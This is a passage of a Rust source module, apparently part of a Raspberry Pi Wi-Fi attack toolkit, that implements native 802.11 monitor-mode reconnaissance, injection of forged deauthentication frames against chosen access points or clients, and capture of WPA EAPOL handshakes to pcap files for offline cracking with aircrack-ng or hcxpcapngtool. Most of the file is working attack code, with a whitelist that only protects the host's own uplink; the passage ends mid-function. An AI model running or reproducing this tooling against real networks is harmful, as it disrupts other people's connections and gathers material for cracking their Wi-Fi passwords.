//! Native 802.11 data plane for pwon_core — v1.7.0 "wifi-native".
#![allow(clippy::doc_overindented_list_items)]
//!
//! Replaces the tcpdump/iw-scan shell pipelines with real packet I/O:
//!   * passive recon      — AF_PACKET capture on a monitor iface, channel hop,
//!                          beacon/probe-response parse (SSID, BSSID, channel,
//!                          signal from radiotap, WEP/WPA/WPA2/WPA3 from IEs)
//!   * deauth injection   — hand-built 802.11 mgmt frames (type 0 / subtype 12)
//!                          sent via AF_PACKET, directed or broadcast
//!   * handshake capture  — EAPOL-Key (LLC/SNAP 888e) frames recorded to a
//!                          classic pcap (DLT 127 radiotap) for aircrack-ng /
//!                          hcxpcapngtool, with M1..M4 classification
//!
//! Control plane (channel set, iface type) stays with `iw` (nl80211) — the
//! correct tool for mode/channel management; only the data plane is native.
//!
//! Wire formats implemented (verified against IEEE 802.11-2016 / 802.1X-2010
//! and public dissector sources on 2026-12-26):
//!   radiotap:  rev(1) pad(1) len(2 LE) present-bmp..., fields per-bit with
//!              natural alignment; antenna signal = i8 dBm (bit 5)
//!   802.11:    frame ctrl(2 LE) dur(2) addr1(6) addr2(6) addr3(6) seq(2 LE);
//!              beacon = type 0 sub 8, body: timestamp(8) beacon_int(2)
//!              capab(2) then IEs; DS param set IE id=3 carries the channel;
//!              RSN IE id=48, WPA vendor IE id=221 OUI 00-50-f2 type 1
//!   deauth:    fc 0x00c0 (LE bytes c0 00), addr1=dst addr2=addr3=BSSID,
//!              seq ctrl = (seq<<4), reason(2 LE)
//!   EAPOL:     after SNAP aa aa 03 00 00 00 88 8e:
//!              ver(1) type(1; 3=EAPOL-Key) len(2 BE) desc_type(1; 2=RSN,
//!              0xfe=pre-RSN) key_info(2 BE) key_len(2 BE) replay(8 BE)...
//!              key_info bits: 3=pairwise, 6=install, 7=ACK, 8=MIC, 9=secure
//!              M1=ACK&!MIC  M2=!ACK&MIC&!secure  M3=ACK&MIC&install  M4=secure
//!
//! AF_PACKET is Linux-only; everything else is portable and unit-tested on
//! any host (`cargo test`). Byte order of radiotap/802.11 headers follows the
//! capturing host (little-endian on all supported Pi targets).

use serde::Serialize;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

// ---------------------------------------------------------------- pure utils

pub fn parse_mac(s: &str) -> Option<[u8; 6]> {
    let parts: Vec<&str> = s.split(':').collect();
    if parts.len() != 6 {
        return None;
    }
    let mut out = [0u8; 6];
    for (i, p) in parts.iter().enumerate() {
        if p.len() != 2 {
            return None;
        }
        out[i] = u8::from_str_radix(p, 16).ok()?;
    }
    Some(out)
}

pub fn mac_str(b: &[u8; 6]) -> String {
    b.iter()
        .map(|x| format!("{:02x}", x))
        .collect::<Vec<_>>()
        .join(":")
}

pub fn mhz_to_channel(mhz: u16) -> Option<u16> {
    // 2.4 GHz ISM: 2412 MHz = ch 1, +5 MHz per channel through ch 14 (2484).
    if (2412..=2484).contains(&mhz) && (mhz - 2412) % 5 == 0 {
        Some((mhz - 2412) / 5 + 1)
    } else {
        None
    }
}

/// Parse "1-13" / "1,6,11" / "3" into a channel list (2.4 GHz only).
pub fn parse_channels(spec: &str) -> Result<Vec<u16>, String> {
    let mut out = Vec::new();
    for part in spec.split(',') {
        let part = part.trim();
        if part.is_empty() {
            continue;
        }
        if let Some((a, b)) = part.split_once('-') {
            let a: u16 = a.trim().parse().map_err(|_| format!("bad channel range '{}'", part))?;
            let b: u16 = b.trim().parse().map_err(|_| format!("bad channel range '{}'", part))?;
            if a > b || a < 1 || b > 14 {
                return Err(format!("channel range out of bounds '{}'", part));
            }
            out.extend(a..=b);
        } else {
            let c: u16 = part.parse().map_err(|_| format!("bad channel '{}'", part))?;
            if !(1..=14).contains(&c) {
                return Err(format!("channel out of bounds '{}'", part));
            }
            out.push(c);
        }
    }
    if out.is_empty() {
        return Err("empty channel list".into());
    }
    out.sort();
    out.dedup();
    Ok(out)
}

// ------------------------------------------------------------------ radiotap

#[derive(Debug, Default, Clone, Serialize)]
pub struct RadiotapInfo {
    pub signal_dbm: Option<i8>,
    pub noise_dbm: Option<i8>,
    pub channel_mhz: Option<u16>,
    pub rate_500kbps: Option<u16>,
}

fn align_to(off: usize, a: usize) -> usize {
    if a == 0 {
        off
    } else {
        off.div_ceil(a) * a
    }
}

/// Parse the radiotap header of a monitor-mode capture. Only the fields we
/// need are decoded; unknown present bits stop the walk (partial info is
/// still useful — signal is what matters).
pub fn parse_radiotap(buf: &[u8]) -> RadiotapInfo {
    let mut info = RadiotapInfo::default();
    if buf.len() < 8 || buf[0] != 0 {
        return info; // not a radiotap header (or bad version)
    }
    let hdr_len = u16::from_le_bytes([buf[2], buf[3]]) as usize;
    if hdr_len < 12 || hdr_len > buf.len() {
        return info;
    }
    // present bitmap is 4 bytes in every real capture (fields 0-31);
    // 802.11 fields start right after it, at offset 12.
    let bmp_len = 4usize;
    let mut bmp: u32 = 0;
    for i in 0..bmp_len {
        bmp |= (buf[8 + i] as u32) << (8 * i);
    }
    let has = |bit: u32| (bmp >> bit) & 1 == 1;

    // Field walk per radiotap spec bit order (0=TSF .. 6=antenna noise).
    let mut off = 8 + bmp_len;
    let take = |off: &mut usize, n: usize, a: usize| -> Option<Vec<u8>> {
        *off = align_to(*off, a);
        if *off + n > hdr_len {
            return None;
        }
        let v = buf[*off..*off + n].to_vec();
        *off += n;
        Some(v)
    };

    if has(0)
        && take(&mut off, 8, 8).is_none() {
            return info;
        }
    if has(1)
        && take(&mut off, 1, 1).is_none() {
            return info;
        }
    if has(2) {
        if let Some(v) = take(&mut off, 2, 2) {
            info.rate_500kbps = Some(u16::from_le_bytes([v[0], v[1]]));
        }
    }
    if has(3) {
        // channel: flags(1) channel(2 LE) fhss(1), field alignment 2
        if let Some(v) = take(&mut off, 4, 2) {
            info.channel_mhz = Some(u16::from_le_bytes([v[1], v[2]]));
        }
    }
    if has(4)
        && take(&mut off, 2, 1).is_none() {
            return info;
        }
    if has(5) {
        if let Some(v) = take(&mut off, 1, 1) {
            info.signal_dbm = Some(v[0] as i8);
        }
    }
    if has(6) {
        if let Some(v) = take(&mut off, 1, 1) {
            info.noise_dbm = Some(v[0] as i8);
        }
    }
    info
}

// ------------------------------------------------------------ 802.11 parsing

#[derive(Debug, Clone, Serialize)]
pub struct BeaconInfo {
    pub ssid: String,
    pub bssid: [u8; 6],
    pub channel: Option<u16>,
    pub privacy: bool,
    pub encryption: String, // OPEN / WEP / WPA / WPA2 / WPA2-WPA3 / WPA3 / WPA-WPA2
}

fn fc_type_subtype(fc: u16) -> (u16, u16) {
    ((fc >> 2) & 0x3, (fc >> 4) & 0xf)
}

fn rsn_classify(rsn: &[u8]) -> (&'static str, bool) {
    // rsn points at IE payload (after id+len).
    // version(2) group(4) pc(2) pairwise(4*pc) ac(2) akm(6*ac) cap(2)
    if rsn.len() < 12 {
        return ("", false);
    }
    let pc = u16::from_le_bytes([rsn[6], rsn[7]]) as usize;
    let mut off = 8 + pc * 4;
    if rsn.len() < off + 2 {
        return ("", false);
    }
    let ac = u16::from_le_bytes([rsn[off], rsn[off + 1]]) as usize;
    off += 2;
    let mut sae = false;
    for _ in 0..ac {
        if rsn.len() < off + 4 {
            break;
        }
        // AKM suite = 4 bytes: OUI 00-50-f2 + type (1=802.1X, 2=PSK, 5=SAE)
        if rsn[off..off + 3] == [0x00, 0x50, 0xf2] && rsn[off + 3] == 5 {
            sae = true; // SAE → WPA3-SAE
        }
        off += 4;
    }
    let cap_off = off;
    let mut mfp = false;
    if rsn.len() >= cap_off + 2 {
        let cap = u16::from_le_bytes([rsn[cap_off], rsn[cap_off + 1]]);
        mfp = cap & 0x0040 != 0 || cap & 0x0080 != 0; // MFP required/capable
    }
    if sae || mfp {
        ("WPA3", sae)
    } else {
        ("WPA2", false)
    }
}

/// Parse an 802.11 MAC header + body (radiotap already stripped).
/// Accepts beacons (type 0 sub 8) and probe responses (type 0 sub 5).
pub fn parse_beacon(frame: &[u8]) -> Option<BeaconInfo> {
    if frame.len() < 24 + 12 {
        return None;
    }
    let fc = u16::from_le_bytes([frame[0], frame[1]]);
    let (typ, sub) = fc_type_subtype(fc);
    if typ != 0 || (sub != 8 && sub != 5) {
        return None;
    }
    let mut bssid = [0u8; 6];
    bssid.copy_from_slice(&frame[10..16]); // addr2 = BSSID for both frame kinds
    let privacy = u16::from_le_bytes([frame[24 + 10], frame[24 + 11]]) & 0x0010 != 0;
    // ^ capability field lives at body+10..12 (after timestamp 8 + beacon_int 2);
    //   for probe responses the body layout differs, so only trust beacons'
    //   privacy bit; probe responses fall back to IE classification below.

    let mut ssid = String::new();
    let mut channel = None;
    let mut rsn: Option<Vec<u8>> = None;
    let mut wpa_ie = false;

    let mut p = 24 + 12; // start of IE list for beacons
    if sub == 5 {
        p = 24 + 12; // probe response: timestamp(8)+beacon_int(2)+capab(2) too
    }
    while p + 2 <= frame.len() {
        let id = frame[p];
        let len = frame[p + 1] as usize;
        if p + 2 + len > frame.len() {
            break;
        }
        let data = &frame[p + 2..p + 2 + len];
        match id {
            0 => {
                ssid = String::from_utf8_lossy(data).to_string();
            }
            3 => {
                if !data.is_empty() {
                    channel = Some(data[0] as u16);
                }
            }
            48 => {
                rsn = Some(data.to_vec());
            }
            221
                if data.len() >= 4 && data[0..3] == [0x00, 0x50, 0xf2] && data[3] == 1 => {
                    wpa_ie = true;
                }
            _ => {}
        }
        p += 2 + len;
    }

    let (rsn_class, sae) = match &rsn {
        Some(r) => rsn_classify(r),
        None => ("", false),
    };
    let encryption = if rsn.is_some() && wpa_ie {
        "WPA-WPA2".to_string()
    } else if rsn.is_some() {
        if sae {
            "WPA3".to_string()
        } else {
            rsn_class.to_string()
        }
    } else if wpa_ie {
        "WPA".to_string()
    } else if privacy {
        "WEP".to_string()
    } else {
        "OPEN".to_string()
    };

    Some(BeaconInfo {
        ssid,
        bssid,
        channel,
        privacy,
        encryption,
    })
}

// -------------------------------------------------------------- EAPOL / pcap

const SNAP_888E: [u8; 8] = [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e];

/// Locate the EAPOL payload start (right after LLC/SNAP 802.1X marker).
pub fn find_eapol(frame: &[u8]) -> Option<usize> {
    frame
        .windows(SNAP_888E.len())
        .position(|w| w == SNAP_888E)
        .map(|p| p + SNAP_888E.len())
}

#[derive(Debug, Clone, Serialize)]
pub struct EapolKeyInfo {
    pub msg: u8, // 1..4 for pairwise M1..M4, 0 = unclassified/GTK
    pub pairwise: bool,
    pub rsn: bool, // descriptor type 2 (RSN) vs 0xfe (pre-RSN)
    pub key_info: u16,
    pub replay: u64,
}

/// Parse an EAPOL-Key frame. Returns None when the frame carries no
/// EAPOL-Key PDU (e.g. EAPOL-Start/Logoff).
pub fn parse_eapol_key(frame: &[u8]) -> Option<EapolKeyInfo> {
    let start = find_eapol(frame)?;
    let e = frame.get(start..)?;
    if e.len() < 9 {
        return None;
    }
    if e[1] != 0x03 {
        return None; // only EAPOL-Key (type 3)
    }
    let desc_type = e[4];
    let key_info = u16::from_be_bytes([e[5], e[6]]);
    let pairwise = (key_info >> 3) & 1 == 1;
    let install = (key_info >> 6) & 1 == 1;
    let ack = (key_info >> 7) & 1 == 1;
    let mic = (key_info >> 8) & 1 == 1;
    let secure = (key_info >> 9) & 1 == 1;
    let msg = if !pairwise {
        0
    } else if ack && mic && install {
        3
    } else if ack && !mic {
        1
    } else if !ack && mic && secure {
        4
    } else if !ack && mic && !secure && !install {
        2
    } else {
        0
    };
    let replay = if e.len() >= 17 {
        u64::from_be_bytes(e[9..17].try_into().unwrap())
    } else {
        0
    };
    Some(EapolKeyInfo {
        msg,
        pairwise,
        rsn: desc_type == 0x02,
        key_info,
        replay,
    })
}

/// True when the frame's addressing ties it to `bssid` (either direction).
pub fn frame_matches_bssid(frame: &[u8], bssid: &[u8; 6]) -> bool {
    // radiotap length first, then 802.11 addrs
    if frame.len() < 8 || frame[0] != 0 {
        return false;
    }
    let rt_len = u16::from_le_bytes([frame[2], frame[3]]) as usize;
    if rt_len < 8 || rt_len + 24 > frame.len() {
        return false;
    }
    let m = rt_len;
    let addr = |o: usize| &frame[m + o..m + o + 6];
    addr(4) == bssid || addr(10) == bssid || addr(16) == bssid
}

/// Write a classic pcap file (global header + records). `dlt` is normally
/// 127 (IEEE802.11 + radiotap, what monitor ifaces deliver) or 105 (plain
/// 802.11). Frames are stored verbatim as received.
pub fn write_pcap(path: &str, dlt: u32, frames: &[(u64, u32, Vec<u8>)]) -> std::io::Result<()> {
    use std::io::Write;
    let mut f = std::fs::File::create(path)?;
    f.write_all(&0xa1b2c3d4u32.to_le_bytes())?; // magic
    f.write_all(&2u16.to_le_bytes())?; // version major
    f.write_all(&4u16.to_le_bytes())?; // version minor
    f.write_all(&0i32.to_le_bytes())?; // thiszone
    f.write_all(&0u32.to_le_bytes())?; // sigfigs
    f.write_all(&262144u32.to_le_bytes())?; // snaplen
    f.write_all(&dlt.to_le_bytes())?; // network
    for (ts_s, ts_us, data) in frames {
        f.write_all(&(*ts_s as u32).to_le_bytes())?;
        f.write_all(&ts_us.to_le_bytes())?;
        f.write_all(&(data.len() as u32).to_le_bytes())?;
        f.write_all(&(data.len() as u32).to_le_bytes())?;
        f.write_all(data)?;
    }
    f.flush()
}

pub fn now_parts() -> (u64, u32) {
    match SystemTime::now().duration_since(UNIX_EPOCH) {
        Ok(d) => (d.as_secs(), d.subsec_micros()),
        Err(_) => (0, 0),
    }
}

// ----------------------------------------------------------- deauth whitelist

/// Parse a comma/whitespace-separated list of MACs (upper or lower case) into
/// a whitelist of BSSIDs. Unparseable tokens are ignored.
pub fn parse_mac_list(s: &str) -> Vec<[u8; 6]> {
    s.split(|c: char| c == ',' || c.is_whitespace())
        .filter_map(|t| parse_mac(t.trim()))
        .collect()
}

/// True when `mac` is present in `whitelist` (byte-wise, so case-insensitive).
pub fn is_mac_whitelisted(mac: &[u8; 6], whitelist: &[[u8; 6]]) -> bool {
    whitelist.iter().any(|w| w == mac)
}

/// Parse BSSIDs this host is associated with out of `iw dev … link` output,
/// e.g. lines like `Connected to aa:bb:cc:dd:ee:ff (on wlan0)`.
pub fn parse_associated_bssids(iw_output: &str) -> Vec<[u8; 6]> {
    iw_output
        .lines()
        .filter_map(|l| {
            l.trim()
                .strip_prefix("Connected to ")
                .and_then(|r| r.split_whitespace().next())
                .and_then(parse_mac)
        })
        .collect()
}

/// Best-effort: every BSSID this host is currently associated with, across all
/// managed interfaces, so the local uplink is never deauthed. Empty if `iw` is
/// unavailable.
fn associated_bssids() -> Vec<[u8; 6]> {
    let mut out = Vec::new();
    if let Ok(o) = std::process::Command::new("iw").arg("dev").output() {
        for line in String::from_utf8_lossy(&o.stdout).lines() {
            if let Some(name) = line.trim().strip_prefix("Interface ") {
                if let Ok(l) = std::process::Command::new("iw")
                    .args(["dev", name.trim(), "link"])
                    .output()
                {
                    out.extend(parse_associated_bssids(&String::from_utf8_lossy(&l.stdout)));
                }
            }
        }
    }
    out
}

/// Effective deauth whitelist: the explicit `extra` BSSIDs, plus any in
/// `$PWON_DEAUTH_WHITELIST`, plus the AP(s) this host is currently associated
/// with. The deauth path skips any BSSID in this set, so your own uplink and
/// protected APs are never kicked.
pub fn effective_deauth_whitelist(extra: &[[u8; 6]]) -> Vec<[u8; 6]> {
    let mut wl = extra.to_vec();
    if let Ok(env) = std::env::var("PWON_DEAUTH_WHITELIST") {
        wl.extend(parse_mac_list(&env));
    }
    wl.extend(associated_bssids());
    wl
}

// ----------------------------------------------------------- deauth building

pub const BROADCAST_MAC: [u8; 6] = [0xff, 0xff, 0xff, 0xff, 0xff, 0xff];

/// Build a complete 802.11 deauthentication frame (26 bytes).
/// fc 0x00c0 LE, addr1=dst, addr2=addr3=BSSID, seq=(seq<<4), reason LE.
pub fn build_deauth_frame(dst: &[u8; 6], bssid: &[u8; 6], reason: u16, seq: u16) -> Vec<u8> {
    let mut f = Vec::with_capacity(26);
    f.extend_from_slice(&0x00c0u16.to_le_bytes()); // frame control: type 0 sub 12
    f.extend_from_slice(&0u16.to_le_bytes()); // duration id
    f.extend_from_slice(dst); // addr1 (receiver)
    f.extend_from_slice(bssid); // addr2 ( transmitter / BSSID)
    f.extend_from_slice(bssid); // addr3 (BSSID)
    f.extend_from_slice(&((seq & 0x3fff) << 4).to_le_bytes()); // seq ctrl
    f.extend_from_slice(&reason.to_le_bytes()); // reason code
    f
}

// ------------------------------------------------------ control plane (iw)

fn run_iw(args: &[&str], _timeout: Duration) -> Result<String, String> {
    let out = std::process::Command::new("iw")
        .args(args)
        .output()
        .map_err(|e| format!("iw exec failed: {}", e))?;
    if !out.status.success() {
        return Err(format!(
            "iw {} failed: {}",
            args.join(" "),
            String::from_utf8_lossy(&out.stderr).trim()
        ));
    }
    Ok(String::from_utf8_lossy(&out.stdout).to_string())
}

fn iw_timeout() -> Duration {
    Duration::from_secs(10)
}

/// Interface type per `iw dev <iface> info` ("type monitor", "type managed"...).
pub fn iface_type(iface: &str) -> Result<String, String> {
    let out = run_iw(&["dev", iface, "info"], iw_timeout())?;
    for line in out.lines() {
        let t = line.trim();
        if let Some(rest) = t.strip_prefix("type ") {
            return Ok(rest.split_whitespace().next().unwrap_or("unknown").to_string());
        }
    }
    Ok("unknown".into())
}

/// List interfaces currently in monitor mode (from `iw dev`).
pub fn list_monitor_ifaces() -> Result<Vec<String>, String> {
    let out = run_iw(&["dev"], iw_timeout())?;
    let mut res = Vec::new();
    let mut cur: Option<String> = None;
    for line in out.lines() {
        if let Some(name) = line.trim().strip_prefix("Interface ") {
            cur = Some(name.to_string());
        } else if let Some(c) = cur.clone() {
            let t = line.trim();
            if t == "type monitor" {
                res.push(c);
            } else if t.starts_with("Interface ") || t.starts_with("Country") {
                // next block; stop scanning this one
                if t.starts_with("Interface ") {
                    cur = None;
                }
            }
        }
    }
    Ok(res)
}

pub fn set_channel(iface: &str, chan: u16) -> Result<(), String> {
    let c = chan.to_string();
    run_iw(&["dev", iface, "set", "channel", &c], iw_timeout())?;
    Ok(())
}

/// Error type carrying the idle distinction: idle=true means "no radio ready"
/// (missing/not-monitor iface) — an expected state, not an engine failure.
#[derive(Debug)]
pub struct WifiError {
    pub idle: bool,
    pub msg: String,
}

impl From<String> for WifiError {
    fn from(m: String) -> Self {
        WifiError { idle: false, msg: m }
    }
}

fn idle(msg: String) -> WifiError {
    WifiError { idle: true, msg }
}

/// Validate that `iface` exists and is in monitor mode.
pub fn require_monitor(iface: &str) -> Result<(), WifiError> {
    match iface_type(iface) {
        Ok(t) if t == "monitor" => Ok(()),
        Ok(t) => Err(idle(format!(
            "iface {} is type '{}' — monitor mode required (create one, e.g. \
             `iw dev {} interface add {}mon type monitor && ip link set {}mon up`, \
             or set wifi.monitor_iface / PWN_CRACK_IFACE)",
            iface, t, iface, iface, iface
        ))),
        Err(e) => Err(idle(format!("iface {} unusable: {}", iface, e))),
    }
}

// --------------------------------------------------------- AF_PACKET (Linux)

#[cfg(target_os = "linux")]
mod packet {
    use libc::{
        c_int, c_void, poll, pollfd, sockaddr, sockaddr_ll, socklen_t, AF_PACKET, POLLIN,
        SOCK_RAW,
    };
    use std::io;
    use std::mem;
    use std::time::Duration;

    const ETH_P_ALL: u16 = 0x0003;
    const RECV_BUF: usize = 4096;

    pub struct PacketSocket {
        pub fd: c_int,
        pub addr: sockaddr_ll,
    }

    impl PacketSocket {
        pub fn bind(iface: &str) -> io::Result<Self> {
            let ciface = std::ffi::CString::new(iface)
                .map_err(|_| io::Error::new(io::ErrorKind::InvalidInput, "bad iface name"))?;
            let idx = unsafe { libc::if_nametoindex(ciface.as_ptr()) };
            if idx == 0 {
                return Err(io::Error::new(
                    io::ErrorKind::NotFound,
                    format!("if_nametoindex({}) failed", iface),
                ));
            }
            let fd =
                unsafe { libc::socket(AF_PACKET, SOCK_RAW, libc::htons(ETH_P_ALL) as c_int) };
            if fd < 0 {
                return Err(io::Error::last_os_error());
            }
            let mut addr: sockaddr_ll = unsafe { mem::zeroed() };
            addr.sll_family = AF_PACKET as u16;
            // network byte order without libc::htons: the libc crate binds it safe on
            // musl but unsafe on macOS; to_be() is the portable, safe equivalent.
            addr.sll_protocol = ETH_P_ALL.to_be();
            addr.sll_ifindex = idx as c_int;
            addr.sll_halen = 0;
            let rc = unsafe {
                libc::bind(
                    fd,
                    &addr as *const sockaddr_ll as *const sockaddr,
                    mem::size_of::<sockaddr_ll>() as socklen_t,
                )
            };
            if rc < 0 {
                let e = io::Error::last_os_error();
                unsafe { libc::close(fd) };
                return Err(e);
            }
            Ok(PacketSocket { fd, addr })
        }

        pub fn recv_timeout(&self, timeout: Duration) -> io::Result<Vec<u8>> {
            let mut pfd = pollfd {
                fd: self.fd,
                events: POLLIN,
                revents: 0,
            };
            let r = unsafe { poll(&mut pfd, 1, timeout.as_millis() as c_int) };
            if r < 0 {
                return Err(io::Error::last_os_error());
            }
            if r == 0 {
                return Err(io::Error::new(io::ErrorKind::WouldBlock, "recv timeout"));
            }
            let mut buf = vec![0u8; RECV_BUF];
            let n = unsafe {
                libc::recvfrom(
                    self.fd,
                    buf.as_mut_ptr() as *mut c_void,
                    buf.len(),
                    0,
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                )
            };
            if n < 0 {
                return Err(io::Error::last_os_error());
            }
            buf.truncate(n as usize);
            Ok(buf)
        }

        pub fn send(&self, data: &[u8]) -> io::Result<()> {
            let addr = self.addr;
            let n = unsafe {
                libc::sendto(
                    self.fd,
                    data.as_ptr() as *const c_void,
                    data.len(),
                    0,
                    &addr as *const sockaddr_ll as *const sockaddr,
                    mem::size_of::<sockaddr_ll>() as socklen_t,
                )
            };
            if n != data.len() as isize {
                return Err(io::Error::last_os_error());
            }
            Ok(())
        }
    }

    impl Drop for PacketSocket {
        fn drop(&mut self) {
            unsafe { libc::close(self.fd) };
        }
    }
}

#[cfg(not(target_os = "linux"))]
mod packet {
    use std::io;
    use std::time::Duration;

    pub struct PacketSocket;

    impl PacketSocket {
        pub fn bind(_iface: &str) -> io::Result<Self> {
            Err(io::Error::new(
                io::ErrorKind::Unsupported,
                "AF_PACKET packet I/O requires Linux (build target)",
            ))
        }
        pub fn recv_timeout(&self, _timeout: Duration) -> io::Result<Vec<u8>> {
            Err(io::Error::new(
                io::ErrorKind::Unsupported,
                "AF_PACKET packet I/O requires Linux (build target)",
            ))
        }
        pub fn send(&self, _data: &[u8]) -> io::Result<()> {
            Err(io::Error::new(
                io::ErrorKind::Unsupported,
                "AF_PACKET packet I/O requires Linux (build target)",
            ))
        }
    }
}

// ------------------------------------------------------- high-level actions

#[derive(Debug, Clone, Serialize)]
pub struct ReconAp {
    pub bssid: String,
    pub ssid: String,
    pub channel: u16,
    pub signal_dbm: Option<i8>,
    pub encryption: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct ReconReport {
    pub ok: bool,
    pub iface: String,
    pub aps: Vec<ReconAp>,
    pub count: usize,
    pub duration_ms: u64,
}

/// Passive recon: hop `channels`, collect beacons/probe-responses for
/// `dwell` each, dedup by BSSID keeping the strongest signal seen.
pub fn recon(iface: &str, channels: &[u16], dwell: Duration) -> Result<ReconReport, WifiError> {
    let t0 = Instant::now();
    require_monitor(iface)?;
    let sock = packet::PacketSocket::bind(iface)
        .map_err(|e| WifiError::from(format!("packet socket: {}", e)))?;

    let mut best: Vec<ReconAp> = Vec::new();
    for &ch in channels {
        if let Err(e) = set_channel(iface, ch) {
            // channel may be disallowed by regdomain — skip, not fatal
            eprintln!("warn: set channel {}: {}", ch, e);
            continue;
        }
        let deadline = Instant::now() + dwell;
        loop {
            let left = deadline.saturating_duration_since(Instant::now());
            if left.is_zero() {
                break;
            }
            match sock.recv_timeout(left.min(Duration::from_millis(100))) {
                Ok(frame) => {
                    if let Some(ap) = parse_capture_frame(&frame, Some(ch)) {
                        merge_ap(&mut best, ap);
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => continue,
                Err(_) => break,
            }
        }
    }

    best.sort_by_key(|a| std::cmp::Reverse(a.signal_dbm.unwrap_or(-128)));
    Ok(ReconReport {
        ok: true,
        iface: iface.to_string(),
        count: best.len(),
        aps: best,
        duration_ms: t0.elapsed().as_millis() as u64,
    })
}

/// Parse one captured frame into a ReconAp (beacon or probe response).
fn parse_capture_frame(frame: &[u8], hop_channel: Option<u16>) -> Option<ReconAp> {
    if frame.len() < 8 || frame[0] != 0 {
        return None; // no radiotap — skip (monitor ifaces deliver radiotap)
    }
    let rt = parse_radiotap(frame);
    let rt_len = u16::from_le_bytes([frame[2], frame[3]]) as usize;
    if rt_len + 24 > frame.len() {
        return None;
    }
    let b = parse_beacon(&frame[rt_len..])?;
    let channel = rt
        .channel_mhz
        .and_then(mhz_to_channel)
        .or(b.channel)
        .or(hop_channel)?;
    Some(ReconAp {
        bssid: mac_str(&b.bssid),
        ssid: b.ssid,
        channel,
        signal_dbm: rt.signal_dbm,
        encryption: b.encryption,
    })
}

fn merge_ap(list: &mut Vec<ReconAp>, ap: ReconAp) {
    for e in list.iter_mut() {
        if e.bssid == ap.bssid {
            if ap.signal_dbm.unwrap_or(-128) > e.signal_dbm.unwrap_or(-128) {
                *e = ap; // stronger signal wins; carries its ssid along
            } else if e.ssid.is_empty() && !ap.ssid.is_empty() {
                e.ssid = ap.ssid.clone(); // backfill name from a later beacon
            }
            return;
        }
    }
    list.push(ap);
}

#[derive(Debug, Clone, Serialize)]
pub struct DeauthReport {
    pub ok: bool,
    /// True when the target BSSID was on the deauth whitelist (or is the local
    /// uplink) and no frames were sent.
    pub skipped: bool,
    pub iface: String,
    pub bssid: String,
    pub target: String, // client MAC or "broadcast"
    pub sent: u32,
    pub channel: u16,
    pub reason: u16,
}

/// Send `count` deauth frames (10 ms spacing) to `client` (or broadcast when
/// `client` is None) on behalf of `bssid`. `channel` must be the AP's channel
/// — injection only reaches clients the radio can hear.
pub fn deauth(
    iface: &str,
    bssid: &[u8; 6],
    client: Option<&[u8; 6]>,
    count: u32,
    channel: u16,
    reason: u16,
    whitelist: &[[u8; 6]],
) -> Result<DeauthReport, WifiError> {
    // Safety gate: never deauth a whitelisted BSSID or our own uplink. This runs
    // before any radio syscall, so a whitelisted target touches no hardware.
    if is_mac_whitelisted(bssid, whitelist) {
        return Ok(DeauthReport {
            ok: true,
            skipped: true,
            iface: iface.to_string(),
            bssid: mac_str(bssid),
            target: match client {
                Some(c) => mac_str(c),
                None => "broadcast".into(),
            },
            sent: 0,
            channel,
            reason,
        });
    }
    require_monitor(iface)?;
    set_channel(iface, channel)
        .map_err(|e| WifiError::from(format!("set channel {} on {}: {}", channel, iface, e)))?;
    let sock = packet::PacketSocket::bind(iface)
        .map_err(|e| WifiError::from(format!("packet socket: {}", e)))?;
    let dst = client.unwrap_or(&BROADCAST_MAC);
    let mut sent = 0u32;
    for seq in 0..count {
        let frame = build_deauth_frame(dst, bssid, reason, seq as u16);
        sock.send(&frame)
            .map_err(|e| WifiError::from(format!("deauth send: {}", e)))?;
        sent += 1;
        std::thread::sleep(Duration::from_millis(10));
    }
    Ok(DeauthReport {
        ok: true,
        iface: iface.to_string(),
        bssid: mac_str(bssid),
        target: match client {
            Some(c) => mac_str(c),
            None => "broadcast".into(),
        },
        skipped: false,
        sent,
        channel,
        reason,
    })
}

#[derive(Debug, Clone, Serialize)]
pub struct CaptureReport {
    pub ok: bool,
    pub iface: String,
    pub channel: u16,
    pub bssid: Option<String>,
    pub seconds: u64,
    pub deauth_sent: u32,
    pub eapol_frames: u32,
    pub keys_seen: Vec<u8>,
    pub handshake_complete: bool,
    pub pcap: Option<String>,
    pub pcap_bytes: u64,
}

/// Capture EAPOL-Key frames on `channel` for `seconds`, optionally firing a
/// deauth burst first (to provoke reassociation). Writes a pcap when at least
/// one EAPOL frame is seen. `bssid` narrows addressing (None = any AP).
#[allow(clippy::too_many_arguments)]
pub fn capture(
    iface: &str,
    bssid: Option<&[u8; 6]>,
    client: Option<&[u8; 6]>,
    channel: u16,
    seconds: u64,
    do_deauth: bool,
    deauth_count: u32,
    reason: u16,
    outdir: &str,
    whitelist: &[[u8; 6]],
) -> Result<CaptureReport, WifiError> {
    require_monitor(iface)?;
    set_channel(iface, channel)
        .map_err(|e| WifiError::from(format!("set channel {} on {}: {}", channel, iface, e)))?;

    // Respect the deauth whitelist: skip the provocation burst for a protected
    // or local-uplink BSSID, but keep capturing passively.
    let do_deauth = do_deauth && bssid.map(|b| !is_mac_whitelisted(b, whitelist)).unwrap_or(true);

    let mut deauth_sent = 0u32;
    if do_deauth {
        if let Some(b) = bssid {
            let dst = client.unwrap_or(&BROADCAST_MAC);
            for seq in 0..deauth_count {
                // best-effort: injection failure must not kill the capture
                if let Ok(sock) = packet::PacketSocket::bind(iface) {
                    let frame = build_deauth_frame(dst, b, reason, seq as u16);
                    if sock.send(&frame).is_ok() {
                        deauth_sent += 1;
                    }
                }
                std::thread::sleep(Duration::from_millis(10));
            }
        }
    }

    let sock = packet::PacketSocket::bind(iface)
        .map_err(|e| WifiError::from(format!("packet socket: {}", e)))?;
    let deadline = Instant::now() + Duration::from_secs(seconds);
    let mut recorded: Vec<(u64, u32, Vec<u8>)> = Vec::new();
    let mut keys: Vec<u8> = Vec::new();
    let mut eapol = 0u32;
    let mut dlt: u32 = 127; // radiotap (monitor default)

    while Instant::now() < deadline {
        let left = deadline.saturating_duration_since(Instant::now());
        match sock.recv_timeout(left.min(Duration::from_millis(200))) {
            Ok(frame) => {
                if find_eapol(&frame).is_none() {
                    continue;
                }
                if let Some(b) = bssid {
                    if !frame_matches_bssid(&frame, b) {
                        continue;
                    }
                }
                if let Some(client_mac) = client {
                    // when a client is given, only keep frames involving it
                    if frame.len() >= 8 && frame[0] == 0 {
